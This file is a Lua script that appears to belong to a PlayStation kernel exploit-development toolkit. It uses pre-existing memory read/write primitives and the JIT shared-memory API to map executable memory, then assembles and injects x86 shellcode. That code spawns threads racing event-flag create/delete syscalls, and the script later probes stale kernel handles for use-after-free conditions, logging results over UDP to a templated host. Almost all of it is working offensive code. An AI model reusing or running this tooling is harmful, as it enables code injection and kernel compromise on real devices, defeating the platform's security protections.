-- race1: native thread churn on the Sony event-flag object family, plus a
-- handle-lifecycle check afterwards.  Includes a tiny x86 assembler so future
-- probes can build real shellcode instead of hand-encoded bytes.
local PC_IP = "${PC_IP}"
local function htons(p) return ((p << 8) | (p >> 8)) & 0xFFFF end
local function parse_ip_le(ip)
    local a,b,c,d = ip:match("(%d+)%.(%d+)%.(%d+)%.(%d+)")
    return (d<<24) | (c<<16) | (b<<8) | a
end
local log_sock = create_socket(AF_INET, SOCK_DGRAM, 0)
local log_addr = malloc(16)
write8(log_addr + 1, 2)
write16(log_addr + 2, htons(${LOG_PORT}))
write32(log_addr + 4, parse_ip_le(PC_IP))
local function logline(s)
    print(s)
    pcall(syscall.sendto, log_sock, s .. "\n", #s + 1, 0, log_addr, 16)
end
local function ev(c, extra)
    logline(string.format('{"probe":"p3","name":"race","c":%q%s}', c, extra or ""))
end
local function hx(v) if type(v) ~= "number" then return '"-"' end return string.format('"0x%X"', v) end

-- ---------------------------------------------------------------- assembler
local code, labels, fixups, fix32 = {}, {}, {}, {}
local function db(...) for _, b in ipairs({ ... }) do code[#code + 1] = b & 0xFF end end
local function dq(v) for i = 0, 7 do db((v >> (8 * i)) & 0xFF) end end
local function mark(n) labels[n] = #code end
local function rel8(op, n)
    code[#code + 1] = op
    code[#code + 1] = 0
    fixups[#fixups + 1] = { idx = #code, name = n }
end
local function rel32(op, n)
    db(op, 0, 0, 0, 0)
    fix32[#fix32 + 1] = { idx = #code - 3, name = n }
end
local function assemble()
    for _, f in ipairs(fixups) do
        local target = labels[f.name]
        assert(target, "missing label " .. f.name)
        local rel = target - f.idx
        assert(rel >= -128 and rel <= 127, "rel8 out of range " .. rel)
        code[f.idx] = rel & 0xFF
    end
    for _, f in ipairs(fix32) do
        local target = labels[f.name]
        assert(target, "missing label " .. f.name)
        local rel = target - (f.idx + 4)
        for i = 0, 3 do code[f.idx + 1 + i] = (rel >> (8 * i)) & 0xFF end
    end
    local t = {}
    for i = 1, #code do t[i] = string.char(code[i]) end
    return table.concat(t)
end

-- ---------------------------------------------------------------- jitshm pair
local base_fd_buf = jit_malloc(8)
local rw_fd_buf = jit_malloc(8)
local rx_fd_buf = jit_malloc(8)
local rw_addr_buf = jit_malloc(8)
local rx_addr_buf = malloc(8)
local name_buf = jit_malloc(16)
jit_write_buffer(name_buf, "race1")
local cret = jit_sceKernelJitCreateSharedMemory(name_buf, 0x8000, 7, base_fd_buf)
local base_fd = jit_read32(base_fd_buf)
jit_sceKernelJitCreateAliasOfSharedMemory(base_fd, 3, rw_fd_buf)
jit_sceKernelJitCreateAliasOfSharedMemory(base_fd, 5, rx_fd_buf)
jit_sceKernelJitMapSharedMemory(jit_read32(rw_fd_buf), 3, rw_addr_buf)
local rw_addr = jit_read64(rw_addr_buf)
local main_rx_fd = jit_send_recv_fd(jit_read32(rx_fd_buf), NEW_JIT_SOCK, NEW_MAIN_SOCK)
sceKernelJitMapSharedMemory(main_rx_fd, 5, rx_addr_buf)
local rx_addr = read64(rx_addr_buf)
ev("boot", string.format(',"cret":%d,"pid":%d,"rw":%s,"rx":%s',
    cret, syscall.getpid(0), hx(rw_addr), hx(rx_addr)))
if rx_addr == 0 or rx_addr > 0x800000000000 then ev("map_fail"); ev("done"); return end

local function write_code(addr, bytes)
    local i = 0
    while i < #bytes do
        local chunk = bytes:sub(i + 1, i + 8)
        while #chunk < 8 do chunk = chunk .. "\xCC" end
        local v = 0
        for j = 8, 1, -1 do v = (v << 8) | chunk:byte(j) end
        jit_write64(addr + i, v)
        i = i + 8
    end
end

-- ------------------------------------------------------------- shared state
local ctrl = malloc(0x40)
local stop = ctrl + 0x00
local count = ctrl + 0x08
local last_create = ctrl + 0x10
local last_delete = ctrl + 0x18
write64(stop, 0)
write64(count, 0)
write64(last_create, 0)
write64(last_delete, 0)

local oname = malloc(32)
write_string(oname, "raceobj")

-- ------------------------------------------------------------- worker code
local entry = rx_addr + 0x200
db(0x49, 0xBC); dq(stop)          -- mov r12, stop
db(0x49, 0xBD); dq(ctrl)          -- mov r13, ctrl
db(0x49, 0xBE); dq(oname)         -- mov r14, name
mark("loop")
db(0xB8, 0x1A, 0x02, 0x00, 0x00)  -- mov eax, 0x21A evf_create
db(0x4C, 0x89, 0xF7)              -- mov rdi, r14
db(0x31, 0xF6)                    -- xor esi, esi
db(0x31, 0xD2)                    -- xor edx, edx
db(0x0F, 0x05)                    -- syscall
db(0x49, 0x89, 0x45, 0x10)        -- mov [r13+0x10], rax
db(0x48, 0x85, 0xC0)              -- test rax, rax
rel8(0x7E, "skip")                -- jle skip
db(0x48, 0x89, 0xC7)              -- mov rdi, rax
db(0xB8, 0x1B, 0x02, 0x00, 0x00)  -- mov eax, 0x21B evf_delete
db(0x0F, 0x05)                    -- syscall
db(0x49, 0x89, 0x45, 0x18)        -- mov [r13+0x18], rax
mark("skip")
db(0x49, 0xFF, 0x45, 0x08)        -- inc qword [r13+8]
db(0x49, 0x8B, 0x04, 0x24)        -- mov rax, [r12]
db(0x48, 0x85, 0xC0)              -- test rax, rax
rel8(0x74, "loop")                -- jz loop
db(0x31, 0xC0)                    -- xor eax, eax
db(0xC3)                          -- ret
local sc = assemble()
write_code(entry, sc)
ev("sc", string.format(',"entry":%s,"len":%d,"rb":%s', hx(entry), #sc, hx(read64(entry))))

-- ------------------------------------------------------------- spawn workers
local N = 4
local thr = {}
local tname = malloc(16)
write_string(tname, "racer")
for i = 1, N do
    thr[i] = malloc(8)
    write64(thr[i], 0)
end
ev("pre_create")
for i = 1, N do
    local ok, ret = pcall(function()
        return scePthreadCreate(thr[i], 0, entry, 0, tname)
    end)
    ev("create", string.format(',"i":%d,"ok":%s,"ret":%d', i, tostring(ok), tonumber(ret) or -999))
end

microsleep(150000)
local c1 = read64(count)
local lc = read64(last_create)
local ld = read64(last_delete)
ev("mid", string.format(',"count":%d,"last_create":%s,"last_delete":%s', c1, hx(lc), hx(ld)))
write64(stop, 1)
microsleep(100000)
local c2 = read64(count)
ev("after_stop", string.format(',"count":%d,"delta":%d', c2, c2 - c1))
for i = 1, N do
    pcall(function() scePthreadJoin(read64(thr[i]), 0) end)
end
ev("joined")

-- ------------------------------------------------------- lifecycle checks
local buf = malloc(8)
local function cs(n, a, b, c)
    local f = func_wrap_with_rax(syscall.syscall_address, n)
    if c then return f(a, b, c) end
    if b then return f(a, b) end
    if a then return f(a) end
    return f()
end
local a = cs(0x21A, oname, 0, 0)
ev("evf_a", string.format(',"id":%s', hx(a)))
ev("evf_a_set", string.format(',"ret":%d', cs(0x220, a, 1)))
ev("evf_a_del", string.format(',"ret":%d', cs(0x21B, a)))
write64(buf, 0)
ev("evf_a_trywait_stale", string.format(',"ret":%d', cs(0x21F, a, 1, 1)))
ev("evf_a_set_stale", string.format(',"ret":%d', cs(0x220, a, 1)))
ev("evf_a_del_stale", string.format(',"ret":%d', cs(0x21B, a)))

local s = cs(0x225, oname, 0, 1)
ev("osem_create", string.format(',"id":%s', hx(s)))
if s and s > 0 then
    ev("osem_post", string.format(',"ret":%d', cs(0x22B, s, 1)))
    ev("osem_trywait", string.format(',"ret":%d', cs(0x22A, s, buf)))
    ev("osem_del", string.format(',"ret":%d', cs(0x226, s)))
    ev("osem_post_stale", string.format(',"ret":%d', cs(0x22B, s, 1)))
    local s2 = cs(0x225, oname, 0, 1)
    ev("osem_recreate", string.format(',"id":%s,"same":%s', hx(s2), tostring(s2 == s)))
    ev("osem_del2", string.format(',"ret":%d', cs(0x226, s2)))
end

ev("done")
